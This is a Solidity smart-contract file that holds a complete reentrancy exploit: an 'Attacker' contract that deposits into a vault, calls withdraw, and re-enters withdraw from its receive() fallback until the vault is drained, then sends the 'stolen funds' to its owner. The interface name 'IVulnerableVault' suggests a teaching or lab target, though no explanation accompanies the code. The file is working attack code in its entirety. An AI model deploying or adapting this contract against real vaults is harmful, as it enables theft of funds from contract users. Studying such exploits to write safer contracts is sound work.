// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw() external;
    function balances(address) external view returns (uint256);
}

contract Attacker {
    IVulnerableVault public vault;
    address public owner;
    uint256 public attackCount;

    event AttackStarted(uint256 vaultBalance);
    event ReentrancyTriggered(uint256 count, uint256 balance);
    event AttackCompleted(uint256 totalStolen);

    constructor(address _vault) {
        vault = IVulnerableVault(_vault);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ether");

        emit AttackStarted(address(vault).balance);

        vault.deposit{value: msg.value}();

        attackCount = 0;
        vault.withdraw();

        emit AttackCompleted(address(this).balance);
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            attackCount++;
            emit ReentrancyTriggered(attackCount, address(vault).balance);
            vault.withdraw();
        }
    }

    function withdrawStolenFunds() external {
        require(msg.sender == owner, "Not owner");
        payable(owner).transfer(address(this).balance);
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}
